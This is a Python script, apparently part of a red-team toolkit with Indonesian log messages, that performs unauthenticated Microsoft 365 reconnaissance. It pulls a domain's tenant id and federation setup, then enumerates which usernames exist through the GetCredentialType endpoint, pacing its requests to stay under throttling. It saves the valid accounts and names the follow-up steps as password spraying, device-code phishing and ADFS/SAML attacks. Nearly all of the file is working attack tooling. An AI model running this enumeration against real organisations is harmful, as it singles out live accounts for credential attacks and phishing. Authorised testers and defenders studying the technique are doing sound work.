#!/usr/bin/env python3
"""offensive-m365 - tenant recon before a password attack.

Unauthenticated Microsoft 365 reconnaissance: tenant id from the OpenID
configuration, federation protocol from GetUserRealm, user existence from
GetCredentialType, and the authentication policy surface. One account per query,
with jitter, because this endpoint counts.
"""
import argparse
import json
import os
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

LOGIN = "https://login.microsoftonline.com"


def tenant_info(domain, timeout):
    url = f"{LOGIN}/{domain}/v2.0/.well-known/openid-configuration"
    r = net.get(url, timeout=timeout)
    if r.status != 200:
        return None
    try:
        d = json.loads(r.text)
    except Exception:
        return None
    issuer = d.get("issuer", "")
    tid = issuer.split("/")[3] if len(issuer.split("/")) > 3 else ""
    return {"tenant_id": tid, "authorization_endpoint": d.get("authorization_endpoint"),
            "token_endpoint": d.get("token_endpoint"),
            "device_code": d.get("device_authorization_endpoint")}


def realm(domain, timeout):
    r = net.get(f"{LOGIN}/common/GetUserRealm.srf?login=admin@{domain}&json=1",
                timeout=timeout)
    if r.status != 200:
        return {}
    try:
        d = json.loads(r.text)
    except Exception:
        return {}
    return {"valid_domain": d.get("ValidDomain"),
            "auth_protocol": d.get("NameSpaceType"),
            "federation": d.get("AuthURL") or d.get("FederationBrandName")}


def exists(user, domain, timeout):
    body = json.dumps({"Username": f"{user}@{domain}", "isOtherIdpSupported": True,
                       "checkPhones": False, "isRemoteNGCSupported": True,
                       "isCookieBannerShown": False, "isFidoSupported": False,
                       "originalRequest": "", "country": "ID", "forceotclogin": False,
                       "isExternalFederationDisallowed": False,
                       "isRemoteConnectSupported": False, "federationFlags": 0})
    r = net.post(f"{LOGIN}/common/GetCredentialType?mkt=en-US", data=body,
                 headers={"Content-Type": "application/json",
                          "Origin": "https://login.microsoftonline.com"},
                 timeout=timeout)
    if r.status != 200:
        return None
    try:
        d = json.loads(r.text)
    except Exception:
        return None
    return {"if_exists": d.get("IfExistsResult"), "has_password": d.get("HasPassword"),
            "mfa": d.get("IsMsaIfExistsResult") if "IsMsaIfExistsResult" in d else None,
            "throttled": d.get("ThrottleStatus")}


def run(a):
    log.banner(f"m365 {a.domain}")
    info = tenant_info(a.domain, a.timeout)
    if info:
        log.ok(f"tenant id: {info['tenant_id']}")
        log.raw(f"    token endpoint: {info['token_endpoint']}")
    else:
        log.warn("bukan tenant M365 (openid config tidak ada)")
        return 1

    rlm = realm(a.domain, a.timeout)
    if rlm:
        log.ok(f"auth: {rlm.get('auth_protocol')} valid={rlm.get('valid_domain')}")
        if rlm.get("federation"):
            log.info(f"federated ke: {rlm['federation']}")

    if a.users:
        users = log.read_list(a.users)
        log.info(f"cek keberadaan {len(users)} user")
        found = []
        for u in users:
            res = exists(u.strip(), a.domain, a.timeout)
            if res is None:
                continue
            n = res.get("if_exists")
            # 0 = ada, 1 = tidak ada, 5 = ada di domain lain, 4 = unknown
            if n == 0:
                log.ok(f"{u} ADA (has_password={res.get('has_password')})")
                found.append(u)
            elif n == 1:
                log.info(f"{u} tidak ada")
            time.sleep(a.delay)
        log.ok(f"{len(found)} akun valid dari {len(users)}")
        if a.out and found:
            log.save(os.path.dirname(a.out) or ".", os.path.basename(a.out),
                     "\n".join(found))

    log.info("langkah berikutnya: password spray terkontrol (1 password, jeda), "
             "device-code phishing, atau ADFS/SAML jika federated")
    if a.evidence:
        log.evidence(a.evidence, "m365.jsonl", {"domain": a.domain, "tenant": info})
    return 0


def add_args(p):
    p.add_argument("domain")
    p.add_argument("--users", default="", help="file daftar username (tanpa @domain)")
    p.add_argument("--delay", type=float, default=1.5)
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_m365", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
